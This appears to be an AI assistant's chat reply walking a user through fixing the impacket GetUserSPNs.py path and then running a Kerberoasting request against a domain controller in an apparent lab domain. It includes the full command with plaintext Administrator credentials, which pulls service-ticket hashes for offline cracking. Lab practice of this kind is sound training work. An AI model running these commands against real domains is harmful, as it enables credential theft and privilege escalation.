Good — impacket's there (installed via pipx), but the command name is different: pipx exposed it as `GetUserSPNs.py`, not `impacket-GetUserSPNs`. And since this just got installed, your current terminal's PATH likely hasn't picked up `~/.local/bin` yet.

**Step 1 — refresh PATH in this shell (or open a new terminal — either works):**
```bash
source ~/.bashrc
```

**Step 2 — confirm it's now runnable:**
```bash
GetUserSPNs.py -h
```
If that shows a help/usage screen, you're good. If it still says "command not found," tell me — we'd fall back to calling it with the full path (`~/.local/bin/GetUserSPNs.py`) or `python3 ~/.local/bin/GetUserSPNs.py`.

**Step 3 — run the actual Kerberoasting request:**
```bash
GetUserSPNs.py spr320.test/Administrator:'shimtoa2024!' -dc-ip 192.168.56.10 -request -outputfile kerberoast_hashes.txt
```
(Confirm `192.168.56.10` is actually DC01's IP in this environment — if you're not sure, run `ipconfig` on DC01 or check your earlier notes rather than assuming.)

**Step 4 — check the result:**
```bash
cat kerberoast_hashes.txt
```

Paste Step 2's output first before running Step 3 — I want to confirm the command actually works before you fire it at the DC.
